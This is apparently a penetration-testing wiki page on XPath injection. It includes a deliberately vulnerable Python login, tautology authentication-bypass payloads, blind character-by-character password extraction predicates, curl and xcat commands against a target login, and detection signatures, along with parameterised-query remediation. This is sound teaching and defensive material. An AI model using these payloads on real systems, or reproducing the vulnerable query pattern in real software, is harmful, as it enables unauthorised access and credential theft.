# XPath Injection

XPath Injection is a security vulnerability in which an attacker injects malicious input into an XPath query to manipulate its logic, bypass authentication, or extract sensitive data from an XML document/database. It occurs when an application builds an XPath expression by concatenating **untrusted user input** without sanitisation or parameterisation, letting the attacker alter the query's structure — the XML analogue of SQL-Injection. Because XPath 1.0 has no access-control model (there are no "tables" or user privileges to restrict scope), a single injectable query often exposes the **entire** XML document.

## How it works

Applications frequently store users, credentials, or configuration in XML and query it with XPath. A typical vulnerable login builds the query from raw input:

```xml
<!-- users.xml -->
<users>
  <user>
    <username>admin</username>
    <password>S3cr3t!</password>
    <role>administrator</role>
  </user>
  <user>
    <username>alice</username>
    <password>hunter2</password>
    <role>user</role>
  </user>
</users>
```

```python
# VULNERABLE: user input concatenated straight into the XPath string
username = request.form["username"]
password = request.form["password"]
query = "//user[username/text()='" + username + "' and password/text()='" + password + "']"
result = tree.xpath(query)
if result:
    login_success()
```

Supplying `username = admin' or '1'='1` and any password produces:

```text
//user[username/text()='admin' or '1'='1' and password/text()='x']
```

The injected `or '1'='1'` makes the predicate always true, returning the first user and bypassing authentication.

## How to identify / test

Probe input fields (login forms, search boxes, filters) with characters that break XPath syntax and watch for errors or logic changes.

- **Break the query** — submit a single quote `'` or `"` and look for a 500 error, XPath parser exception, or changed behaviour.
- **Boolean differential** — compare a true condition vs a false one:

```text
Payload (TRUE):   ' or '1'='1
Payload (FALSE):  ' or '1'='2
```

If the true payload logs you in / returns results and the false one does not, the input feeds an XPath predicate.

```bash
# Boolean-based test against a login endpoint
curl -s -d "username=admin' or '1'='1&password=x" http://target/login   # -> success page
curl -s -d "username=admin' or '1'='2&password=x" http://target/login   # -> failure page
```

- **Error signatures** to grep for in responses: `XPathException`, `Invalid expression`, `unexpected token`, `SystemID`, `javax.xml.xpath`, `XPathEvalError`.

## Authentication-bypass payloads

Classic predicate-tautology payloads (try in username, password, or both):

```text
' or '1'='1
' or ''='
admin' or '1'='1
' or 1=1 or ''='
x' or name()='username' or 'x'='y
'] | //user/*[contains(*,'') or '1'='1
```

A comment-style truncation (XPath has no comment operator like SQL `--`, so attackers instead balance the expression):

```text
Username:  admin' or '1'='1
Password:  ' or '1'='1
```

resolving to `//user[username/text()='admin' or '1'='1' and password/text()='' or '1'='1']`, which is unconditionally true.

## Blind XPath extraction

When the app returns only a boolean (login success/failure, results/no-results) and never echoes data, extract the document character-by-character using true/false predicates — analogous to [[Blind-SQL-Injection]].

- **Count nodes** to map structure:

```text
' or count(/*)=1 and '1'='1          # is there exactly 1 root element?
' or count(//user)=2 and '1'='1      # how many <user> nodes?
```

- **Discover element names** position by position:

```text
' or string-length(name(/*[1]))=5 and '1'='1        # root name length
' or substring(name(/*[1]),1,1)='u' and '1'='1      # first char of root name
```

- **Extract field values** one character at a time:

```text
' or substring(//user[1]/password,1,1)='S' and '1'='1
' or substring(//user[1]/password,2,1)='3' and '1'='1
```

Each request that returns the "true" behaviour confirms a character; iterate over position and candidate character to reconstruct the full value. This is tedious by hand, so automate.

## Tools

- **xcat** — dedicated blind XPath extraction tool that automates the character-by-character oracle:

```bash
xcat run --method GET --true-string "Welcome" \
  http://target/login username "admin" password "x" \
  --payload-arg username
```

- **Burp Suite Intruder** — brute the substring position/character grid using a boolean grep-match.
- **wfuzz / ffuf** — fuzz payload lists against the parameter and diff response length/content.
- **Custom Python** with `requests` looping over `substring(...,i,1)=CHAR` predicates.

## Impact

- Authentication bypass and privilege escalation (log in as the first/admin user).
- Full disclosure of the XML store — credentials, PII, keys, configuration — since XPath 1.0 offers no per-node access control.
- Data manipulation logic bypass and, in chained scenarios, a foothold for further attacks (e.g. exposed creds reused elsewhere).

## Detection (blue team)

- Log and alert on XPath parser exceptions (`XPathException`, `XPathEvalError`) in application logs.
- WAF/IDS signatures for tautology and metacharacter patterns in parameters: `' or '`, `or 1=1`, `count(`, `substring(`, `string-length(`, `name(`.
- Monitor for high-volume boolean-differential request bursts against a single endpoint (blind-extraction fingerprint).
- Flag authentication endpoints that return different responses for `'1'='1` vs `'1'='2` inputs.

## Remediation / secure configuration

- **Use parameterised XPath** — bind user input as variables via `XPathVariableResolver` (Java) or precompiled expressions with variables (`lxml`/`libxml2`), so input can never change query structure:

```python
# SAFE: input bound as variables, not concatenated
from lxml import etree
query = etree.XPath("//user[username/text()=$u and password/text()=$p]")
result = query(tree, u=username, p=password)
```

- **Input validation / allowlisting** — reject or encode XPath metacharacters (`' " [ ] ( ) / = *` and functions) where free-form input is not required.
- **Escape** single/double quotes and disallow expression syntax if variables are unavailable.
- Prefer a proper database with access controls over flat XML files for credential storage; hash passwords so a dump is not directly usable.
- Return generic authentication errors (no XPath exception details) to deny attackers an oracle.
- Apply least privilege and defence-in-depth; treat XPath input exactly as you would SQL input.

## References

- OWASP — XPath Injection / Testing for XPath Injection (WSTG)
- PortSwigger — XML and XPath injection
- OWASP — XPath Injection Defense (Injection Prevention Cheat Sheet)
- Tool: xcat — https://github.com/orf/xcat

## Related
- SQL-Injection — closely analogous injection class and mindset
- [[Blind-SQL-Injection]] — blind boolean extraction parallels blind XPath
- [[XML-eXternal-entity(XXE)-Injection]] — sibling XML-parsing vulnerability
- [[Error-based-Basic-Injection]] — analogous error-based technique
- [[CRLF-injection]] — another web injection technique
- [[Web-Application-Penetration-Test]] — web testing hub
- XML Injection in APIs — the XML-parsing injection surface as it appears on SOAP, XML-RPC and XML-accepting REST endpoints.
